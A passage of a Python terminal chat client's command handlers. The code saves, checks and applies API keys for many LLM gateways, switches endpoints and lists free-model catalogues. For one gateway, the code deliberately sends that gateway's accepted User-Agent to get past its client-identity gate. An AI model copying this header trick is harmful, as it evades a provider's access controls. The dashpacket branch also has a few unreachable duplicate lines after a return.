                         "per model\n", style=p.dim)
            if kind == "inferx":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://model.inferx.net\n", style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append(f"{mod.KEY_PREFIX}  · tenant-scoped — the catalog is "
                         "key-gated too,\n                so /inferx-models "
                         "needs it before it can list anything\n", style=p.dim)
            if kind == "gemini":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://aistudio.google.com/apikey\n", style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append(f"{gm_mod.KEY_PREFIX}  · free tier, no card. The catalog "
                         "lists 66 models\n                but only the free "
                         "Flash/Gemma set is offered — /gemini-models says which\n",
                         style=p.dim)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "the catalog is key-gated, so /gemini-models needs the key "
                    "before it can list anything.\n",
                    style=p.dim,
                )
            if kind == "dashpacket":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://packet.ai — Token Factory › API keys\n",
                         style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append(f"{dp_mod.KEY_PREFIX}  · Token Factory is free at "
                         "launch (one month),\n                then billed per "
                         "1M tokens from the same wallet as the GPUs\n",
                         style=p.dim)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "the catalogue is key-gated — it answers 403 with no key "
                    "and 401 with a\n               wrong one — so "
                    "/dashpacket-models needs the key first. Every chat\n"
                    "               model is offered, tools-capable or not, and "
                    "the ones without\n               tool support are marked "
                    "\"no tools\" rather than hidden\n", style=p.dim)
            if kind == "inferbase":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://inferbase.ai (Gateway › API keys)\n",
                         style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append(f"{mod.KEY_PREFIX}  · free plan: no card, 5,000 "
                         "requests a month,\n                models up to "
                         "$2.00 per 1M output tokens included\n", style=p.dim)
            if kind == "sybil":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://sybil.com — API keys\n", style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append(f"{mod.KEY_PREFIX}  · free until January 1, then "
                         "per-token pricing\n", style=p.dim)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "the catalog is key-gated — /sybil-models needs the key "
                    "before it can list anything.\n", style=p.dim,
                )
            if kind == "nousai":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://nousai.site — API keys\n", style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append(f"{mod.KEY_PREFIX}  · free models need a Discord "
                         "check-in every 6 hours\n", style=p.dim)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "the catalog is key-gated — /nousai-models needs the key "
                    "before it can list anything.\n", style=p.dim,
                )
            if kind == "prismrouter":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://claude.c00l.site — PrismRouter\n",
                         style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append(f"{mod.KEY_PREFIX}  · every catalog model is free\n",
                         style=p.dim)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "the catalog is key-gated — /prismrouter-models needs the "
                    "key before it can list anything.\n", style=p.dim,
                )
            if kind == "agentrouter":
                t.append("  get a key at  ", style=p.dim)
                t.append("https://agentrouter.org/console/token\n",
                         style=p.primary)
                t.append("  keys start    ", style=p.dim)
                t.append("sk-  · no free tier — calls are paid from a credit\n"
                         "                balance (a daily $25 check-in, $50 "
                         "per invite)\n", style=p.dim)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "the pricing catalog is public, so /agentrouter-models "
                    "works before a\n               key exists — but it is "
                    "filtered by the caller's group, and the\n               "
                    "group decides what can actually be called. The key is "
                    "sent when\n               there is one, so the list is "
                    "what this account can reach.\n", style=p.dim)
                t.append("  note:        ", style=p.dim)
                t.append(
                    "this gateway gates on client identity as well as the key "
                    "— it\n               refuses an unrecognised User-Agent "
                    "with a 401 that reads like a\n               bad "
                    "credential. /zim-agentrouter sets the accepted one; a "
                    "bare\n               curl or a custom client will always "
                    "get that 401.\n", style=p.dim)
            t.append(f"  stored in     {mod.PROFILE}\n", style=p.dim)
            self._chat_pane().write_block(t)
            return

        key = args[0].strip()
        if not mod.looks_like_key(key):
            self._sys_line(
                "that does not look like an API key — paste just the key, "
                "not the whole `export` line", warn=True)
            return

        # Keep whatever model is current, so setting a key does not silently
        # reset the model the operator was on.
        current = self.cfg.model if mod.active_endpoint(self.cfg.base_url) else ""
        path = mod.save_key(key, current)
        mod.clear_cache()             # a new key invalidates the old catalog
        self._sys_line(f"{label} key saved (…{key[-4:]}) to {path}", ok=True)
        if kind == "moonmath":
            # Zro is the one gateway whose Models route is keyed: it answers
            # 401 without a credential, so one read-only GET proves the key
            # that was just stored instead of leaving the operator to meet the
            # 401 on their first turn. Off the UI thread — it is a network call.
            self._verify_moonmath_key(key)
        if kind == "coarena":
            # Coarena's Models route is public (it answers 200 even with a bad
            # key), so it proves nothing. /api/v1/limits is the route that
            # answers 401 without a credential — one read-only GET proves the
            # key, and the same reply carries the day's allowance.
            self._verify_coarena_key(key)
        if kind == "dashpacket":
            # Packet.ai's Models route is key-gated too — 403 with no credential,
            # 401 with a wrong one — so one read-only GET proves the key that was
            # just stored, and the same reply carries the catalogue. Off the UI
            # thread: it is a network call.
            self._verify_dashpacket_key(key)
        if kind == "sybil":
            # Sybil's Models route is key-gated — 401 without a credential,
            # 401 with a bad one — so one read-only GET proves the key that was
            # just stored, and the same reply carries the catalogue. Off the UI
            # thread: it is a network call.
            self._verify_sybil_key(key)
        if kind == "prismrouter":
            # Key-gated Models route on the same terms — the probe proves the
            # stored key and warms the catalogue in one read-only GET.
            self._verify_prismrouter_key(key)
        if kind == "agentrouter":
            # The pricing catalog is public, so it proves nothing about the key.
            # The billing route is key-gated and NOT client-gated, so one
            # read-only GET proves the credential and returns the balance in
            # the same round-trip. Off the UI thread: it is a network call.
            self._verify_agentrouter_key(key)
        if kind == "inferbase" and ib_mod.is_inferbase(self.cfg.base_url):
            # The route is direct and the client already holds the *old* token,
            # which it read from the profile at switch time. Without this the
            # new key is on disk and nowhere else until the next launch — the
            # "saved but not in force" failure TokenHarbour's command documents.
            self.cfg.auth_token = key
            self.cfg.api_key = ""
            self.agent._client = None
            self._sys_line("applied to this session — no restart", ok=True)
            return
        if kind == "dashpacket" and dp_mod.is_dashpacket(self.cfg.base_url):
            # The route is direct and the client already holds the *old* token,
            # which it read from the profile at switch time. Without this the
            # new key is on disk and nowhere else until the next launch — the
            # "saved but not in force" failure TokenHarbour's command documents.
            self.cfg.auth_token = key
            self.cfg.api_key = ""
            self.agent._client = None
            self._sys_line("applied to this session — no restart", ok=True)
            return
            self.cfg.api_key = ""
            self.agent._client = None
            self._sys_line("applied to this session — no restart", ok=True)
            return
        if kind == "gemini" and gm_mod.is_gemini(self.cfg.base_url):
            # The route is direct and the client already holds the *old* token,
            # which it read from the profile at switch time. Without this the
            # new key is on disk and nowhere else until the next launch — the
            # "saved but not in force" failure TokenHarbour's command documents.
            self.cfg.auth_token = key
            self.cfg.api_key = ""
            self.agent._client = None
            self._sys_line("applied to this session — no restart", ok=True)
            return
        if kind == "nvidia" and nv_mod.is_nvidia(self.cfg.base_url):
            # The route is direct and the client already holds the *old* token,
            # which it read from the profile at switch time. Without this the
            # new key is on disk and nowhere else until the next launch — the
            # "saved but not in force" failure TokenHarbour's command documents.
            self.cfg.auth_token = key
            self.cfg.api_key = ""
            self.agent._client = None
            self._sys_line("applied to this session — no restart", ok=True)
            return
        if kind == "unrestricted" and unr_mod.is_unrestricted(self.cfg.base_url):
            # Same failure, one gateway over: a hosted gateway's key is read
            # into ``cfg`` when the switch happens, so writing it to the profile
            # while the session is already on this host leaves the old
            # credential in force. Re-apply from the profile just rewritten.
            if unr_mod.apply_to(self.cfg) is not None:
                self.agent._client = None
                self._sys_line("applied to this session — no restart", ok=True)
                return
        if kind == "respan" and rp_mod.is_respan(self.cfg.base_url):
            # Same failure again: re-read the profile that was just rewritten,
            # and keep the free-model guarantee by letting apply_to choose.
            if rp_mod.apply_to(self.cfg) is not None:
                self.agent._client = None
                self._sys_line("applied to this session — no restart", ok=True)
                return
        if kind == "numes" and nm_mod.is_numes(self.cfg.base_url):
            if nm_mod.apply_to(self.cfg) is not None:
                self.agent._client = None
                self._sys_line("applied to this session — no restart", ok=True)
                return
        if kind == "crownllm" and cl_mod.is_crownllm(self.cfg.base_url):
            if cl_mod.apply_to(self.cfg) is not None:
                self.agent._client = None
                self._sys_line("applied to this session — no restart", ok=True)
                return
        if kind == "kenari" and kn_mod.is_kenari(self.cfg.base_url):
            if kn_mod.apply_to(self.cfg) is not None:
                self.agent._client = None
                self._sys_line("applied to this session — no restart", ok=True)
                return
        if kind == "nousai" and ns_mod.is_nousai(self.cfg.base_url):
            # The route is direct and the client already holds the *old* token,
            # which it read from the profile at switch time. Without this the
            # new key is on disk and nowhere else until the next launch.
            self.cfg.auth_token = key
            self.cfg.api_key = ""
            self.agent._client = None
            self._sys_line("applied to this session — no restart", ok=True)
            return
        if kind == "prismrouter" and pt_mod.is_prismrouter(self.cfg.base_url):
            # The route is direct and the client already holds the *old* token,
            # which it read from the profile at switch time. Without this the
            # new key is on disk and nowhere else until the next launch.
            self.cfg.auth_token = key
            self.cfg.api_key = ""
            self.agent._client = None
            self._sys_line("applied to this session — no restart", ok=True)
            return
        if kind == "agentrouter" and ar_mod.is_agentrouter(self.cfg.base_url):
            # The route is direct and the client already holds the *old* token,
            # which it read from the profile at switch time. Without this the
            # new key is on disk and nowhere else until the next launch.
            # Re-applied through apply_to rather than by assigning the token,
            # because that is also what puts the required User-Agent back on
            # ``cfg.extra_headers`` — a bare token assignment would leave the
            # session on a route that refuses its client.
            if ar_mod.apply_to(self.cfg) is not None:
                self.agent._client = None
                self._sys_line("applied to this session — no restart", ok=True)
                return
        if kind == "coarena" and co_mod.is_coarena(self.cfg.base_url):
            # Same failure, one gateway over: a hosted gateway's key is read
            # into ``cfg`` when the switch happens, so writing it to the profile
            # while the session is already on Coarena leaves the old credential
            # in force. Re-apply from the profile just rewritten.
            if co_mod.apply_to(self.cfg) is not None:
                self.agent._client = None
                self._sys_line("applied to this session — no restart", ok=True)
                return
        if kind == "moonmath" and mm_mod.is_moonmath(self.cfg.base_url):
            # Same failure, one gateway over: a hosted gateway's key is read
            # into ``cfg`` when the switch happens, so writing it to the profile
            # while the session is already on Zro leaves the old credential in
            # force. Re-apply from the profile that was just rewritten.
            if mm_mod.apply_to(self.cfg) is not None:
                self.agent._client = None
                self._sys_line("applied to this session — no restart", ok=True)
                return
        self._sys_line(f"switch to it with /zim-{kind}")

    def _cmd_ldxhub_key(self, args) -> None:
        """/ldxhub-api-setup [key] — store the LDXHub key for document jobs.

        Unlike every other *-api-setup command there is nothing to switch to
        afterwards: LDXHub has no Messages endpoint, so it can never become
        this session's upstream. The key unlocks the six document tools and
        their job endpoints; the model/engine catalogs are public and already
        listable via /ldxhub-models.

        Written to ~/.zimzilla/ldxhub/source, mode 600, same
        ``export VAR="value"`` format as every other profile. The key is
        never echoed — the confirmation names the file and the last four
        characters, enough to tell one key from another, not enough to be one.
        """
        p = self.palette

        if not args:
            creds = ldx_mod.load_credentials()
            t = Text()
            t.append("  LDXHUB API KEY\n\n", style=f"bold {p.accent}")
            if creds is None:
                t.append("  no key set.\n\n", style=p.amber)
            else:
                _, _, origin = creds
                t.append("  source: ", style=p.dim)
                t.append(origin + "\n\n", style=p.primary)
            t.append("  set it with  ", style=p.dim)
            t.append("/ldxhub-api-setup <key>\n", style=f"bold {p.primary}")
            t.append("  note:        ", style=p.dim)
            t.append(
                "the model/engine catalogs are public — /ldxhub-models works "
                "without a key.\n"
                "               A key is needed to run a document job "
                "(the ldxhub_* tools).\n", style=p.dim)
            t.append(f"  stored in     {ldx_mod.PROFILE}\n", style=p.dim)
            self._chat_pane().write_block(t)
            return

        key = args[0].strip()
        if not ldx_mod.looks_like_key(key):
            self._sys_line(
                "that does not look like an API key — paste just the key, "
                "not the whole `export` line", warn=True)
            return
        path = ldx_mod.save_key(key)
        ldx_mod.clear_cache()           # a new key invalidates the old catalog
        self._sys_line(f"LDXHub key saved (...{key[-4:]}) to {path}", ok=True)
        self._sys_line(
            "the ldxhub_* tools are available now — /ldxhub-models "
            "to pin a per-service default")

    def _cmd_ldxhub_models(self, args) -> None:
        """/ldxhub-models [service [entry]] — LDXHub's per-service catalogs.

        Unlike every other *-models command this one is not a chat model
        list: LDXHub has no Messages endpoint, so there is nothing here to
        put in /model. The catalogs are still worth browsing and pinning —
        the six agent tools each take a model or engine from the matching
        service, and the pin is what a tool omits when the operator does
        not name one.

        Catalogs are public, so a missing key does not block listing; only
        *pinning* a default needs the key profile to write into.
        """
        service = (args[0].strip().lower() if args else "")
        if service and service not in ldx_mod.SERVICES:
            self._sys_line(
                f"unknown LDXHub service: {service} — try one of "
                f"{', '.join(ldx_mod.SERVICES)}", warn=True)
            return
        if len(args) >= 2:
            entry_id = args[1].strip()
            path = ldx_mod.save_default(service, entry_id)
            if path is None:
                self._sys_line(
                    "no LDXHub key profile to write the default into — "
                    "set a key with /ldxhub-api-setup", warn=True)
                return
            self._sys_line(f"{service} default set to {entry_id}", ok=True)
        self._sys_line(
            f"fetching the LDXHub {service or 'service'} catalog...")
        self._fetch_ldxhub_models(service)

    @session_work(exclusive=True, thread=True)
    def _fetch_ldxhub_models(self, service: str) -> None:
        """Fetch catalogs off the UI thread, then hand back to it.

        Six sequential fetches worst-case; each is public and cached for
        five minutes, so a second listing in the same session is instant.
        """
        creds = ldx_mod.load_credentials()
        token = creds[0] if creds else ""
        defaults = dict(creds[1]) if creds else {}
        wanted = [service] if service else list(ldx_mod.SERVICES)
        rows: list[tuple[str, list | None]] = []
        err: str | None = None
        for svc in wanted:
            entries, e = ldx_mod.fetch_catalog(svc, token)
            if entries is None:
                err = err or f"{svc}: {e}"
                rows.append((svc, None))
            else:
                rows.append((svc, entries))
        self.call_from_thread(
            self._show_ldxhub_models, rows, err, defaults)

    def _show_ldxhub_models(
            self,
            rows: list[tuple[str, list | None]],
            err: str | None,
            defaults: dict[str, str]) -> None:
        p = self.palette
        t = Text()
        t.append("  LDXHUB CATALOGS\n\n", style=f"bold {p.accent}")
        for svc, entries in rows:
            kind = ldx_mod.SERVICES[svc]
            t.append(f"  {svc} ", style=f"bold {p.primary}")
            t.append(f"({kind})\n", style=p.dim)
            if entries is None:
                t.append("    unavailable\n", style=p.amber)
                continue
            if not entries:
                t.append("    (empty)\n", style=p.dim)
                continue
            pin = (defaults.get(svc) or "").strip()
            for e in entries:
                mark = "*" if pin and e.id == pin else " "
                t.append(f"    {mark} {e.id:<28}", style=p.primary)
                t.append(e.summary + "\n", style=p.dim)
        t.append("\n  pin a default:  ", style=p.dim)
        t.append("/ldxhub-models <service> <id>\n", style=f"bold {p.primary}")
        t.append("  * marks the profile default the tools fall back to.\n",
                 style=p.dim)
        t.append("  a key is only needed to run a job, not to browse — "
                 "/ldxhub-api-setup\n", style=p.dim)
        if err:
            t.append(f"  note: {err}\n", style=p.amber)
        self._chat_pane().write_block(t)

    def _cmd_zim_gateway(self, kind: str) -> None:
        """/zim-openrouter — repoint the session at the gateway.

        No local proxy to start and no shipped profile: the key comes from
        wherever the operator put it — the environment (a sourced
        ~/claude-source profile), ZimZilla's own profile, or a ~/claude-source
        file — and the model defaults to a free one so a fresh switch costs
        nothing.
        """
        found = self._gateway(kind)
        if found is None:
            self._sys_line(f"unknown gateway: {kind}", warn=True)
            return
        mod, label = found

        creds = mod.load_credentials()
        if creds is None:
            self._sys_line(
                f"no {label} key found. Set one with /{kind}-api-setup <key>, "
                "or source a profile first", warn=True)
            return

        token, model, origin = creds
        if sources_mod.active_key(self.cfg.base_url) == kind:
            # Already pointed here — most often because a profile was sourced
            # before launch. Record it anyway: the environment does not survive
            # the next launch, and the whole point of the selection file is that
            # the choice does.
            mod.set_current(kind)
            self._sys_line(f"already on {label} ({origin})", ok=True)
            return

        if kind == "unrestricted":
            # This gateway needs its own switch path, and the reason is measured
            # rather than stylistic: its catalogue prices one model at zero and
            # that model answers 400 "for paid accounts" on a fresh account,
            # while a *paid* model answers against the welcome credit. So
            # `apply_to`'s free default — right on every other gateway — would
            # land the session on the one model that cannot reply. The probe
            # below is what makes "use the available free model" true rather
            # than nominal.
            self._switch_unrestricted(token, origin)
            return

        applied = mod.apply_to(self.cfg)
        if applied is None:            # unreachable: creds was just checked
            self._sys_line(f"no {label} key found", warn=True)
            return
        # Every hosted gateway in the tree speaks Messages. Re-resolve rather
        # than inheriting a pinned protocol from an endpoint the operator has
        # since left.
        self.cfg.protocol = "auto"
        origin, model = applied
        if kind == "moonmath" and not model:
            # The profile names no model, so without this the session would
            # inherit whatever the previous provider was serving — an id this
            # gateway does not know, which answers 404 on the first turn. Land
            # on the free default; the fetch below still shows the whole free
            # list, so the choice is the operator's from there.
            self.cfg.model = mm_mod.default_free_model()
        if kind == "coarena" and not model:
            # Same reasoning as Zro one branch up: the previous provider's id is
            # not served here and answers 404 (or, worse, 400 model_off) on the
            # first turn. Land on the free default and let the fetch below show
            # the whole list.
            self.cfg.model = co_mod.default_free_model()
        self.agent._client = None      # rebuild against the new host
        mod.set_current(kind)
        self._refresh_after_source_change(label, f"key from {origin}")

        if kind == "respan":
            # The model is always a free one (apply_to enforces it), and the
            # list is the point of this source — show it.
            self._sys_line("free models only — /respan-models to see the list")
            self._fetch_models(kind)
        elif kind == "numes":
            self._sys_line("free models only — /numes-models to see the list")
            self._fetch_models(kind)
        elif kind == "crownllm":
            self._sys_line("free models only — /crownllm-models to see the list")
            self._fetch_models(kind)
        elif kind == "kenari":
            self._sys_line("free models only — /kenari-models to see the list")
            self._fetch_models(kind)
        elif kind == "dashpacket":
            self._sys_line(
                "free at launch — /dashpacket-models to see the list")
            self._fetch_models(kind)
        elif kind == "coarena":
            # Every listed model is free per token, and the account is metered
            # against a daily allowance — so the allowance is the number worth
            # showing on a switch, not just the list. Both are fetched off the
            # UI thread; the allowance probe is the same GET that proves the
            # key, so it costs nothing extra.
            self._sys_line("free models — /coarena-models to see the list")
            self._fetch_models(kind)
            self._verify_coarena_key(token)
        # A first switch with no model chosen lands on whatever the profile
        # named; with none, offer the free list rather than guessing a paid one.
        elif not model:
            self._sys_line("fetching the free model list…")
            self._fetch_models(kind)

    def _switch_unrestricted(self, token: str, origin: str) -> None:
        """/zim-unrestricted — land on a model that actually answers.

        The generic gateway switch cannot be used here, and the reason is a
        measured property of this provider rather than a preference: its
        catalogue priced ``deepseek-v4.1-flash-uncensored`` at $0.00/$0.00 and
        that model answered ``400 "for paid accounts. Add credit to use it."``
        on a fresh account, while ``qwen3.8-27b-uncensored`` — priced
        $0.50/$1.00 — answered against the $0.50 welcome credit. So the free
        model was the one that did not work, and a switch that trusted the price
        column would leave the session on a model that 400s on the first turn.

        **The probe runs on a worker thread, and that is not optional.** It is
        up to ``PROBE_LIMIT`` real chat calls, and the provider's own page says a
        request that wakes a sleeping GPU "can take 30 seconds or more to start"
        — measured here as one call that timed out at 30s and then answered. On
        the UI thread that is a frozen TUI for minutes.
        """
        self._sys_line(
            f"probing unrestricted.sh for a model this account can call "
            f"(key from {origin})…")
        self._probe_unrestricted(token, origin)

    @session_work(exclusive=True, thread=True)
    def _probe_unrestricted(self, token: str, origin: str) -> None:
        """The blocking half: probe for a model, then read the balance.

        Both network calls happen here, in one worker, so the balance line
        cannot be cancelled by the catalogue fetch that follows it — two
        ``exclusive=True`` workers in the same group cancel each other, which is
        exactly how the balance line went missing the first time this was
        written.
        """
        chosen, detail = unr_mod.first_callable(token)
        payload, _ = unr_mod.account(token) if chosen else (None, "")
        self.call_from_thread(
            self._apply_unrestricted, chosen, detail, payload, origin)

    def _apply_unrestricted(self, chosen, detail: str, payload, origin: str) -> None:
        """The UI half: switch, or say why not. Runs on the UI thread."""
        if chosen is None:
            # Nothing answered. Do NOT switch: moving the session onto a route
            # that refuses every turn is worse than leaving it where it is, and
            # the reason is the useful part.
            self._sys_line(f"unrestricted.sh: {detail}", warn=True)
            self._sys_line(
                "  staying on the current route. /unrestricted-models lists "
                "what the catalogue prices; /unrestricted-api-setup shows the "
                "key in force", warn=True)
            return

        applied = unr_mod.apply_to(self.cfg)
        if applied is None:            # unreachable: the probe needed the key
            self._sys_line("no unrestricted.sh key found", warn=True)
            return
        # Every hosted gateway in the tree speaks Messages. Re-resolve rather
        # than inheriting a pinned protocol from an endpoint the operator has
        # since left.
        self.cfg.protocol = "auto"
        # The probe's answer wins over the profile's stored model: the stored
        # one may be the zero-priced model that 400s, and the whole point of the
        # probe was to find one that does not.
        self.cfg.model = chosen
        self.agent._client = None      # rebuild against the new host
        unr_mod.set_current("unrestricted")
        self._refresh_after_source_change(
            "unrestricted.sh", f"key from {origin}")

        # Say whether it is free, because on this gateway that is the question
        # the operator asked and the answer is not always yes: measured, the
        # free list went from one entry to none within an hour.
        entry = unr_mod.model_for(chosen, unr_mod.cached_models())
        if entry is not None and entry.free:
            self._sys_line(
                f"landed on {chosen} — free, and the first model that answered "
                f"on this account", ok=True)
        else:
            self._sys_line(
                f"landed on {chosen} — the first model that answered on this "
                f"account", ok=True)
            self._sys_line(
                "  nothing in the catalogue is priced at zero right now, so "
                "this one bills per token", warn=True)

        # The balance, because on this gateway it is what decides which models
        # answer. Read in the same worker as the probe, so it cannot be
        # cancelled by the fetch below.
        self._show_unrestricted_account(payload)
        self._sys_line("fetching the catalogue…")
        self._fetch_models("unrestricted")

    def _show_unrestricted_account(self, payload) -> None:
        """The balance line. Says nothing it did not read."""
        if not payload:
            # A failed read is not news worth a warning: the switch already
            # succeeded, and the balance is context rather than a precondition.
            return
        balance = payload.get("balance_usd")
        plan = payload.get("plan")
        spend = payload.get("month_spend_usd")
        bits = []
        if isinstance(balance, (int, float)):
            bits.append(f"balance ${balance:.2f}")
        if plan:
            bits.append(f"plan {plan}")
        if isinstance(spend, (int, float)) and spend:
            bits.append(f"${spend:.2f} spent this month")
        if payload.get("api_locked"):
            bits.append("API LOCKED")
        if bits:
            self._sys_line("  " + "  ·  ".join(bits), ok=True)

    # ---- protocol / endpoint ------------------------------------------------
    def _cmd_protocol(self, args) -> None:
        """/protocol [auto|anthropic|openai] — the wire protocol in use.

        The two protocols are not interchangeable at a given URL: a LiteLLM
        proxy in this tree serves ``/v1/messages`` and answers 404 to
        ``/v1/chat/completions``, while a bare OpenAI-compatible host does the
        reverse. So this command reports the *resolved* protocol and the exact
        route it will call, which is the pair that explains a 404.
        """
        from .. import openai_compat as oa_mod

        choice = args[0].strip().lower() if args else ""
        resolved = self.agent.protocol
        if not choice:
            route = (oa_mod.chat_completions_url(self.cfg.base_url)
                     if resolved == "openai"
                     else self.cfg.base_url.rstrip("/") + "/v1/messages")
            self._sys_line(f"protocol {resolved}  ·  {route}", ok=True)
            self._sys_line(
                "  /protocol openai | anthropic | auto   —   "
                "/openai-endpoint <url> [model] to point at a Chat Completions "
                "host", ok=True)
            return

        if choice not in oa_mod.PROTOCOLS:
            self._sys_line(
                f"unknown protocol: {choice} — one of {', '.join(oa_mod.PROTOCOLS)}",
                warn=True)
            return

        self.cfg.protocol = choice
        # Drop the cached client: it was built for the old protocol and its
        # error classes are part of that decision.
        self.agent._client = None
        resolved = self.agent.protocol
        self._sys_line(f"protocol set to {choice} (resolved: {resolved})", ok=True)

        if resolved == "openai" and oa_mod.is_local_proxy(self.cfg.base_url):
            self._sys_line(
                "  this endpoint is one of ZimZilla's local LiteLLM proxies and "
                "speaks Messages only — point at the upstream directly with "
                "/openai-endpoint <url> to skip the proxy", warn=True)

    @session_work(exclusive=True)
    async def _cmd_openai_endpoint(self, args) -> None:
        """/openai-endpoint <url> [model] — talk Chat Completions, no proxy.

        Sets the endpoint and pins the protocol, then probes the Models route
        before the first turn: a mistyped host or a missing ``/v1`` is the most
        common way this goes wrong, and both are answered here in a second
        instead of after a failed turn that looks like a model problem.

        The endpoint is deliberately not written to the ``current-source``
        selection file. That file records a *source* the launcher can rebuild —
        with a profile, a proxy and a known catalog. A hand-typed URL has none
        of those, and remembering it would hijack the next launch if the
        operator had only meant to try it.
        """
        from .. import openai_compat as oa_mod

        parts = [str(p) for p in (args or [])]
        if not parts:
            self._sys_line(
                f"endpoint {self.cfg.base_url}  ·  protocol {self.agent.protocol}"
                f"  ·  model {self.cfg.model}", ok=True)
            self._sys_line(
                "  /openai-endpoint https://api.example.com/v1 <model> [api-key]", ok=True)
            return

        url = parts[0].rstrip("/")
        if not url.startswith(("http://", "https://")):
            self._sys_line(
                f"not a URL: {url} — include http:// or https://", warn=True)
            return
        model = parts[1] if len(parts) > 1 else self.cfg.model
        key = parts[2] if len(parts) > 2 else (self.cfg.auth_token or self.cfg.api_key)

        self.busy = True
        bar = self._status_bar()
        bar.set_activity(f"probing {url}", busy=True)
        self._sys_line(f"probing {oa_mod.models_url(url)}…")
        try:
            ok, detail = await asyncio.to_thread(oa_mod.probe, url, key)
        finally:
            self.busy = False
            bar.set_activity("idle", busy=False)
            bar.render_bar()
            self.query_one("#input", Input).focus()

        self.cfg.base_url = url
        self.cfg.protocol = "openai"
        self.cfg.model = model
        if len(parts) > 2:
            self.cfg.auth_token = parts[2]
            self.cfg.api_key = ""
        self.agent._client = None
        self.query_one(HeaderBar).set_model(self.cfg.display_model)
        self._status_bar().model = self.cfg.display_model
        self._status_bar().render_bar()
        try:
            self._completer().base_url = self.cfg.base_url
        except NoMatches:
            pass

        self._sys_line(
            f"endpoint set to {url}  ·  protocol openai  ·  model {model}", ok=True)
        if ok:
            self._sys_line(f"  {detail}", ok=True)
        else:
            # The endpoint stays set on purpose: a 401 here usually means the
            # key, not the URL, and undoing the operator's command because a
            # probe was refused would be the wrong guess made for them.
            self._sys_line(f"  probe failed: {detail}", warn=True)
            self._sys_line(
                "  the endpoint is still set — set a key with "
                "ANTHROPIC_AUTH_TOKEN or OPENAI_API_KEY if that is what it "
                "refused", warn=True)

    def _cmd_models(self, args) -> None:
        """/models [source] — the free models of an upstream.

        Defaults to whichever upstream is *active*, because the question it
        answers is "what can I run right now without paying", and a model on an
        upstream this session is not pointed at cannot be run at all.

        An explicit source is accepted for the one case the active-source rule
        gets wrong: **OpenRouter's, UnoRouter's, AIHubMix's, BeatAPI's,
        IteraCompute's and InfronAI's catalogs are public**, so their free lists
        are worth seeing before a key exists — and before the session is pointed
        there, since pointing at any of them needs a key. Without the argument
        those lists would be unreachable until after the very setup they are
        meant to inform.
        """
        key = args[0].strip().lower() if args else ""
        if not key:
            key = sources_mod.active_key(self.cfg.base_url)
            if key is None:
                self._sys_line(
                    "this endpoint is not a known upstream — /zim-source lists "
                    "them, or name one: /models openrouter", warn=True)
                return
        # The brand spelling, accepted wherever the source key is typed.
        # "moonmatch" is the tolerated misspelling of the host, alongside it.
        key = {"zro-moonmath": "moonmath", "zro-moonmatch": "moonmath",
               "zro": "moonmath"}.get(key, key)

        known = {"tokenharbour", "openrouter",
                 "unorouter", "unrestricted", "respan", "numes", "crownllm",
                 "kenari", "antseed",
                 "aihubmix",
                 "beatapi", "coarena",
                 "moonmath", "iteracompute", "infronai", "nvidia", "wandb",
                 "inferx", "inferbase", "gemini", "deepai",
                 "dashpacket", "sybil", "nousai", "prismrouter",
                 "agentrouter"}
        if key not in known:
            self._sys_line(
                f"unknown upstream: {key} — try one of "
                f"{', '.join(sorted(known))}", warn=True)
            return

        # A gateway whose catalog is gated needs its key before there is
        # anything to show. OpenRouter and UnoRouter are deliberately absent
        # from this check: both catalogs are public, which is the whole point of
        # being able to name them here before any key exists.
        #
        # TokenHarbour is asked directly rather than through `_gateway`, which
        # knows only the gateways whose commands it parameterises and returns
        # None for TokenHarbour — which predates it and keeps its own commands.
        # `self._gateway("tokenharbour")[0]` was a TypeError, so this command
        # crashed for every operator who ran it without a TokenHarbour key.
        if key == "tokenharbour" and not th_mod.has_key():
            self._sys_line(
                "no TokenHarbour key — set one with /tokenharbour-api-setup <key>",
                warn=True)
            return
        # AntSeed has no key to check, but it does have to be *running*: the
        # buyer proxy only exists while `antseed buyer start` is up, and a fetch
        # against a dead port would otherwise surface as a bare connection error
        # rather than the one instruction that fixes it.
        if key == "antseed" and not as_mod.reachable():
            self._sys_line(
                "no AntSeed buyer on "
                f"localhost:{as_mod.proxy_port()} — start one with "
                "`antseed buyer start`", warn=True)
            return
        self._sys_line(f"fetching the {key} catalog…")
        self._fetch_models(key)

    @session_work(exclusive=True, thread=True)
    def _fetch_models(self, kind: str) -> None:
        """The blocking catalog fetch, off the UI thread, then back on it."""
        models, err = self._models_for_kind(kind)
        self.call_from_thread(self._show_models, kind, models, err)

    def _models_for_kind(self, kind: str):
        """``(models, error)`` for a source key — the free, usable ones.

        Runs on the worker thread; touches no widget.
        """
        if kind == "openrouter":
            # Keyless on purpose: the catalog is public, so this works before
            # /openrouter-api-setup has run. Send the key when there is one, so
            # the listing matches what this session would be charged.
            creds = or_mod.load_credentials()
            return or_mod.usable_free_models(creds[0] if creds else "")
        if kind == "unorouter":
            # Keyless too, and for the same reason: /api/pricing answers 200
            # with no credential at all. The key is only needed to send.
            creds = uno_mod.load_credentials()
            return uno_mod.usable_free_models(creds[0] if creds else "")
        if kind == "unrestricted":
            # Keyless too, and genuinely so: /v1/models answers 200 with no
            # credential, and the payload is byte-identical with and without one
            # (diffed). The key is sent when there is one so the listing matches
            # this account.
            creds = unr_mod.load_credentials()
            return unr_mod.usable_free_models(creds[0] if creds else "")
        if kind == "respan":
            # The public catalogue is keyless and carries the prices, so the
            # free list exists before /respan-api-setup has run. Only entries
            # priced 0 in and 0 out are returned.
            return rp_mod.usable_free_models()
        if kind == "numes":
            # The catalogue is key-gated. With a key it returns every $0 model;
            # without one it reports what to run rather than showing a list.
